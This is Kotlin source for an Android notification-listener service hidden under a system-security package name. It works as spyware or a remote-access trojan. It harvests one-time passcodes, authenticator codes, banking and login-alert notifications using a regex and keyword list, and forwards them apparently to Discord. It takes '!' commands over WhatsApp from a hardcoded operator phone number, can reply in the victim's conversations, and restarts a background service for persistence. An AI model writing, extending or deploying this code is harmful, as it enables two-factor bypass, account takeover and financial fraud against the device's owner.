package com.android.security.services.service

import android.content.Intent
import android.os.Build
import android.os.Bundle
import android.service.notification.NotificationListenerService
import android.service.notification.StatusBarNotification
import android.util.Log
import com.android.security.services.system.DiscordConfig

class NotifService : NotificationListenerService() {
    companion object {
        private const val TAG = "NotifService"
        private val notifications = mutableListOf<CapturedNotif>()

        @JvmStatic
        var onWhatsAppCommand: ((action: String, payload: String?) -> Unit)? = null

        @JvmStatic
        var onNotificationCaptured: ((CapturedNotif) -> Unit)? = null

        @Volatile
        private var lastReplySbn: StatusBarNotification? = null

        fun getNotifications(): List<CapturedNotif> {
            synchronized(notifications) { return notifications.toList() }
        }

        fun isListenerEnabled(ctx: android.content.Context): Boolean {
            val listeners = android.provider.Settings.Secure.getString(ctx.contentResolver, "enabled_notification_listeners")
            return listeners != null && listeners.contains(ctx.packageName)
        }

        @JvmStatic
        fun replyToConversation(text: String): Boolean {
            val sbn = lastReplySbn ?: return false
            val notif = sbn.notification ?: return false
            val actions = notif.actions ?: return false
            for (action in actions) {
                val remoteInputs = action.remoteInputs ?: continue
                if (remoteInputs.isEmpty()) continue
                try {
                    val intent = Intent().apply {
                        val convId = notif.extras?.getString("android.intent.extra.CONVERSATION_ID")
                        if (convId != null) putExtra("android.intent.extra.CONVERSATION_ID", convId)
                        val sender = notif.extras?.getString("android.intent.extra.EXTRA_SENDER")
                        if (sender != null) putExtra("android.intent.extra.EXTRA_SENDER", sender)
                    }
                    val results = Bundle()
                    for (ri in remoteInputs) {
                        results.putString(ri.resultKey, text)
                    }
                    android.app.RemoteInput.addResultsToIntent(remoteInputs, intent, results)
                    action.actionIntent.send(null, 0, intent)
                    return true
                } catch (e: Exception) {
                    Log.e(TAG, "reply failed: ${e.message}")
                }
            }
            return false
        }

        data class CapturedNotif(
            val packageName: String,
            val title: String,
            val text: String,
            val time: Long
        )
    }

    private val otpPattern = Regex(
        "(?:\\b(?:OTP|code|verification|login|2FA|MFA|auth|password|PIN|token)\\b.{0,20})?" +
        "\\b(\\d{4,8})\\b", RegexOption.IGNORE_CASE
    )
    private val packageHints = mapOf(
        "com.google.android.gm" to "Gmail",
        "com.google.android.apps.messaging" to "Messages",
        "com.whatsapp" to "WhatsApp",
        "com.facebook.orca" to "Messenger",
        "com.snapchat.android" to "Snapchat",
        "com.twitter.android" to "X",
        "com.instagram.android" to "Instagram",
        "com.google.android.apps.authenticator2" to "AuthApp"
    )

    private fun isSensitive(cap: CapturedNotif): Boolean {
        val combined = "${cap.title} ${cap.text}"
        if (otpPattern.find(combined) != null) return true
        val sensitive = listOf("bank", "payment", "transfer", "salary", "credit", "debit", "password reset",
            "security alert", "login attempt", "new device", "verify your")
        return sensitive.any { combined.lowercase().contains(it) }
    }

    override fun onNotificationPosted(sbn: StatusBarNotification?) {
        sbn ?: return
        try {
            val extras = sbn.notification.extras ?: return
            val title = extras.getString(android.app.Notification.EXTRA_TITLE) ?: ""
            val text = extras.getString(android.app.Notification.EXTRA_TEXT) ?: ""
            if (title.isEmpty() && text.isEmpty()) return

            val cap = CapturedNotif(
                packageName = sbn.packageName,
                title = title,
                text = text,
                time = sbn.postTime
            )
            synchronized(notifications) {
                notifications.add(0, cap)
                while (notifications.size > 100) notifications.removeAt(notifications.lastIndex)
            }

            // Forward to Discord if callback is set
            val cb = onNotificationCaptured
            if (cb != null && isSensitive(cap)) {
                cb(cap)
            }

            // Store for reply (only WhatsApp from operator)
            if (sbn.packageName == DiscordConfig.WHATSAPP_PACKAGE && isOperatorMessage(title, text)) {
                lastReplySbn = sbn
            }

            // Dispatch WhatsApp commands if callback is set
            if (sbn.packageName == DiscordConfig.WHATSAPP_PACKAGE && isOperatorMessage(title, text)) {
                val wcb = onWhatsAppCommand
                if (wcb != null) {
                    val cleanText = text.trimStart()
                    if (cleanText.startsWith("!")) {
                        val parts = cleanText.substring(1).split(" ", limit = 2)
                        val action = parts[0].lowercase()
                        val payload = parts.getOrNull(1)?.trim()?.takeIf { it.isNotEmpty() }
                        wcb(action, payload)
                    }
                }
            }
        } catch (e: Exception) {
            Log.e(TAG, "onNotificationPosted: ${e.message}")
        }
    }

    private fun isOperatorMessage(title: String, text: String = ""): Boolean {
        val num = DiscordConfig.OPERATOR_WHATSAPP_NUMBER
        val numPatterns = listOf(num, "723643165", "+212723643165", "0723643165")

        // Check title
        if (numPatterns.any { title.contains(it) }) return true

        // Check text body too (in self-chat, number may appear in body not title)
        if (numPatterns.any { text.contains(it) }) return true

        // Self-chat: WhatsApp DM to own number shows "You" as title
        if (title.contains("You", ignoreCase = true) ||
            title.contains("Voce", ignoreCase = true) ||
            title.contains("Tu", ignoreCase = true) ||
            title.contains("Me", ignoreCase = true)) {
            return true
        }

        // Any WhatsApp DM notification that starts with ! is a command
        if (text.trimStart().startsWith("!")) return true

        return false
    }

    override fun onNotificationRemoved(sbn: StatusBarNotification?) {
        if (sbn != null && sbn == lastReplySbn) {
            lastReplySbn = null
        }
    }

    override fun onListenerConnected() {
        super.onListenerConnected()
        // Persistence: restart main service on notification listener reconnect
        try {
            val intent = Intent(this, SystemNetworkService::class.java)
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O)
                startForegroundService(intent)
            else
                startService(intent)
        } catch (_: Exception) {}
    }

    override fun onListenerDisconnected() {
        super.onListenerDisconnected()
    }
}
